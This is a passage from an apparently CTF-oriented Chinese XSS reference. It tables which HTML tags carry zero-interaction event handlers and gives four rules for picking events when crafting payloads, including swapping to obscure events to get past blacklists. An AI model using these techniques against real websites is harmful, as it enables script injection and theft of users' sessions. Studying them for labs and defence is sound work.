| `onwheel` / `onscroll`（人为） | 滚轮 / 手动滚动 |
| `ontouchstart` / `ontouchend` | 触屏 |
| `onfocus`（不带 autofocus）/ `onblur` | 手动点进点出 |
| `ondblclick` | 双击 |

**注意**：`onmouseover` 这类偶尔也会中——有些靶场 bot 用的是真实浏览器窗口，鼠标默认停在 (0,0) 或会动一下，但那属于运气，不能当方案。

### 10.4 按标签反查（写 payload 时最常用）

| 标签 | 能挂的零交互事件 |
|---|---|
| `img` | `onerror`、`onload` |
| `svg` | `onload`、`onbegin`（SMIL）、`onend`、`onrepeat` |
| `input` | `onfocus`（配 `autofocus`）、`onblur`、`oninput`、`onchange` |
| `details` | `ontoggle` |
| `body` | `onload`、`onpageshow`、`onhashchange`、`onresize` |
| `iframe` | `onload`、`onerror` |
| `video` / `audio` | `onerror`、`onloadedmetadata`、`onplay`、`onended` |
| `marquee` | `onstart` |
| 任意元素 | `onanimationstart`、`ontransitionend`、`onpointerover` |

### 10.5 选事件的四条原则

1. **能发请求就 `onerror` / `onload`**，这是最通用的两个；`src=x` 走同域 404 比打外域稳得多。
2. **发不出请求就 `onfocus` + `autofocus`**，它是唯一「不等任何外部条件、解析完立刻执行」的事件。
3. **事件名被黑名单拦了就换同级别冷门事件**：`onanimationstart`、`ontoggle`、`onbegin`，触发条件一样是零交互。
4. **`this` 只在能自然触发该事件的元素上才有意义**（见 9.2），换了标签就老实写 `new Image().src`。